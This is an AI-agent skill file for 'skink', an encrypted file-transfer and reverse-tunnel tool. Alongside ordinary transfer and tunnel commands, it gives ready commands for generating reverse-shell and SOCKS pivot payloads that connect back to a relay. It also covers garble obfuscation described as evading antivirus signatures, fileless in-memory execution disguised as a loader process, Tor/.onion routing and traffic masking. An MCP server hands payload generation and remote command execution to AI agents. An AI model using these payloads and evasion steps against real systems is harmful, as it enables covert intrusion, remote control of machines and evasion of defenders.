---
name: skink
description: "Use for ANY task involving skink: encrypted file transfer (send/receive files or folders), running a relay, reverse tunnels to expose local services, reverse shells, SOCKS5 pivots, remote command execution, and routing skink through Tor/SOCKS5/HTTP proxies or .onion hidden services. Triggers: 'skink'; 'transfer/send a file securely or encrypted'; 'start/run a relay'; 'expose localhost / a local service publicly'; 'reverse shell'; 'tunnel SSH/RDP/HTTP/web'; 'SOCKS5 proxy/pivot'; 'run a command on/through the relay'; 'route through Tor'; '.onion relay'; skink MCP server; skink --agent/--output json. Also use when installing, configuring, hardening, or debugging a skink relay or tunnel, or wiring skink into an AI agent."
license: MIT
metadata:
  author: octagono
  version: "1.0"
---

# Skink

Encrypted file transfer **and** reverse-tunnel platform (ngrok/frp/Chisel-like). Move files, expose local services, and pivot networks through one encrypted tunnel. Single binary, PAKE identity exchange, XChaCha20-Poly1305 encryption, optional Noise-protocol tunnels, QUIC/WSS transports, multi-hop relay chaining, and SOCKS5/HTTP-proxy routing (incl. Tor).

Assumed in PATH (else `~/.local/bin/skink`). Project + full docs: `README.md`. Deep operational scenarios (reverse shells end-to-end, Tor/onion relay setup, multi-hop chaining, VPS hardening): `references/operations.md`.

## CRITICAL gotchas (agents get these wrong)

1. **`--socks5`, `--connect`, and `--pass` are GLOBAL flags — they MUST come before the subcommand.**
   - OK: `skink --socks5 127.0.0.1:9050 tunnel --server relay:9090 ...`
   - OK: `skink --pass SECRET send file.txt` (or set `SKINK_PASS` env)
   - FAILS: `skink tunnel --server ... --socks5 ...` -> `flag provided but not defined: -socks5`
   - `relay` has NO `--pass` flag at all. Set the relay password via global `--pass` (before `relay`) or `SKINK_PASS` env.

2. **Tunnel data port = control port + 1, and it is not in any flag list.** Control on `--tunnel-port` (default `9090`); the yamux data session runs on `9091` (= control+1). Both must be open in firewalls. Forgetting `9091` is the #1 reason tunnel/exec silently fail to connect.

3. **`tunnel` and `exec` subcommands redefine `--pass` with their own default (`pass123`).** The global `--pass` is shadowed. You MUST pass `--pass` AFTER the subcommand:
   - OK: `skink tunnel --server relay:9090 --pass REALPASS ...`
   - FAILS: `skink --pass REALPASS tunnel --server relay:9090 ...` (global ignored, uses `pass123` → PAKE handshake EOF)

4. **Only `--transport tcp` and `wss` traverse a SOCKS5/HTTP proxy (Tor).** QUIC uses UDP and cannot go through a TCP proxy. Use `--transport tcp|wss` when proxying.

5. **Local targets bypass `--socks5` automatically** (loopback, LAN/private IPs, `localhost` via `IsLocalIP`). A remote or `.onion` relay is proxied; a localhost relay is dialed direct. To test proxy routing, point at a non-local server.

6. **HTTP tunnels require auth headers to curl.** The relay allocates a subdomain + bearer token. Access requires BOTH:
   `curl -H "Host: <subdomain>:<port>" -H "Authorization: Bearer <token>" http://relay:<http-port>/`
   Without them you get `400`/`401`, which is NOT a real failure of the tunnel.

7. **Default relay password is `pass123`** (`DEFAULT_PASSPHRASE`). Always set a real password via `--pass`/`SKINK_PASS` before exposing any relay.

8. **Relay port model (memorize):**
   - File transfer: `9009-9013` (`--ports`)
   - Tunnel control: `9090` (`--tunnel-port`)
   - Tunnel data: `9091` (= control+1, implicit)
   - Tunnel HTTP proxy: `8080` (`--tunnel-http-port`)
   - Metrics (optional): `9092`

9. **Private tunnels auto-generate access tokens.** `--private` allocates no public port. The client logs `access token: <64-hex>`. Operators use `skink tunnel --server relay:9090 --access TOKEN --local localhost:PORT` to connect.

10. **Subdomains are lowercase.** Case-insensitive matching now. Use lowercase subdomains in URLs.

11. **SOCKS5 tunnels get a public relay port.** The relay allocates a SOCKS5 front-port — operators use `curl --socks5 relay:PORT http://target`. The payload also runs a local SOCKS5 proxy on 127.0.0.1:1080.

12. **Payload builds auto-strip symbols (`-s -w`)** on every build. `--garble` auto-enables `GARBLE_EXPERIMENTAL_CONTROLFLOW=1` for control-flow obfuscation.

13. **Relay supports `--config PATH`** for YAML configuration (`RelayConfigFile` struct). CLI flags override YAML values.

14. **Tunnel supports `--config PATH`** for YAML configuration (`ConfigFile` struct with 24+ fields including transport, rekey, dummy_traffic, ACLs).

15. **New flags:** `--rekey-interval N` (PFS), `--acl-allow`/`--acl-deny` (per-tunnel ACLs), `--adaptive-window` (RTT tuning), `--stun-server` (STUN), `--compress gzip|deflate|none`, `--dns remote|local|both` (SOCKS5 DNS), `--embedded-relay PORT` (P2P fallback), `--migrate host:port`.

## Command reference

> For the complete CLI reference — all commands, flags, and usage examples — see [README.md](../README.md). Below are the gotcha-context command patterns agents most frequently need.

**File transfer** (default public relay: `relay.octagono.dev:9009`):
```bash
skink send --code SECRET file.txt
SKINK_SECRET=SECRET skink                    # receive (Linux/macOS, no `receive` subcommand)
```

**Relay:**
```bash
skink --pass SECRET relay --tunnel-port 9090 --tunnel-http-port 8080
skink --pass SECRET relay --tunnel-port 9090 --allow-exec    # enable remote exec
skink relay --config /etc/skink/skink-relay.yaml             # YAML config (CLI overrides)
```
Firewall: `9009-9013`, `9090-9091`, `8080`.

**Tunnels:**
```bash
skink tunnel --server relay:9090 --type tcp --local localhost:22
skink tunnel --server relay:9090 --type socks5                # relay gets public SOCKS5 port + local :1080
skink tunnel --server relay:9090 --type http --local :3000 --private  # token-only
skink tunnel --server relay:9090 --transport wss --type tcp --local :22  # WSS through CDN
skink tunnel --config /etc/skink/skink-client.yaml            # YAML config (CLI overrides)
```

**Payloads** (must be run from the skink source tree; from a go.mod root directory):
```bash
cd /path/to/skink/repo
skink payload shell --relay relay:9090 --pass SECRET
skink payload socks --relay relay:9090 --pass SECRET
```
Config is baked into the binary via `-X`-prefixed ldflags — no runtime config files.

## Security Research Features

### In-memory execution (--memexec)
Receive a binary and execute it directly from memory (no disk artifact on Linux):
```bash
SKINK_SECRET=XXX skink --memexec --yes
```
Linux uses memfd_create + execveat. The process appears as `/memfd:ld-linux.so.2` in /proc.

### Container memory limit (--memlimit)
Set Go soft memory limit to prevent OOM in containers:
```bash
skink relay --memlimit 256
# or env: SKINK_MEMLIMIT=256
```

### Dummy traffic padding (--dummy-traffic)
Inject periodic dummy heartbeat messages to mask tunnel traffic patterns:
```bash
skink tunnel --server relay:9090 --type tcp --local :22 --dummy-traffic 30s
```

### garble obfuscated builds
Build with symbol + string + control-flow obfuscation for reduced AV signature matching:
```bash
make garble          # full obfuscated build
make garble-tunnel   # tunnel-only
make garble-release  # cross-compile all platforms
skink payload shell --relay relay:9090 --pass SECRET --garble  # obfuscated payload
```
Uses `-literals -tiny -seed=random` + `GARBLE_EXPERIMENTAL_CONTROLFLOW=1` (automatic).
All payload builds also strip symbols (`-s -w` ldflags).

### PGO optimized builds
Profile-guided optimization for 2-14% runtime improvement:
```bash
make build-pgo  # requires ./default.pgo profile
```

## Reverse shell pattern (brief)

The target exposes a local bind shell through an outbound tunnel to the relay; you connect to the relay's allocated public port (or the SOCKS5 pivot). See `references/operations.md` for the three full patterns (skink-on-target bind shell, SOCKS5 pivot, no-skink classic one-liner), multi-hop chaining, and `.onion` hidden-service relay setup.

## Agent integration

- **Structured output:** `skink --output json ...` or the meta-flag `skink --agent ...` (sets `--quiet --log-format json --output json --yes`). Always prefer one of these in scripted/agent contexts.
- **Semantic exit codes (branch on these):**
  `0` ok - `1` general - `2` auth - `3` network - `4` bad input - `5` timeout - `6` unavailable
- **MCP server:** `skink-mcp` (build via `make build-mcp` or the `cmd/mcp` entrypoint) exposes 12 tools (`send_file`, `receive_files`, `tunnel_start`, `tunnel_list`, `tunnel_stop`, `tunnel_access`, `relay_start`, `generate_payload`, `exec_command`, `generate_code`, `noise_keygen`, `version`) and 5 resources over stdio. Tools support `transport` (tcp/wss/quic), `config` (YAML), and `--garble` payload obfuscation. Wire it into opencode/Claude/Cursor as a local MCP server.

## Debugging checklist

- `send`/`receive` hang at the relay step -> relay ports `9009-9013` not reachable, or wrong `--relay` host.
- `tunnel`/`exec` hang or refuse -> data port `9091` (= control+1) not open on the relay.
- `flag provided but not defined: -socks5` (or `-connect`, `-pass`) -> global flag placed after the subcommand. Move it before: `skink --socks5 X tunnel ...`.
- HTTP tunnel returns `400`/`401` -> missing `Host:` + `Authorization: Bearer` headers on the curl.
- Tor: `--socks5` set but connection times out -> QUIC transport used. Force `--transport tcp|wss`.
- `--version` shows stale string -> built without the version ldflag. Rebuild with `make build` (uses `git describe --tags --always`).

## Reference

- Project source + README: the `skink` repo (`AGENTS.md` hierarchy describes every package).
- Deep scenarios (reverse shells end-to-end, Tor/onion relay hidden service, multi-hop relay chaining, VPS install + firewall, opsec notes): `references/operations.md`.
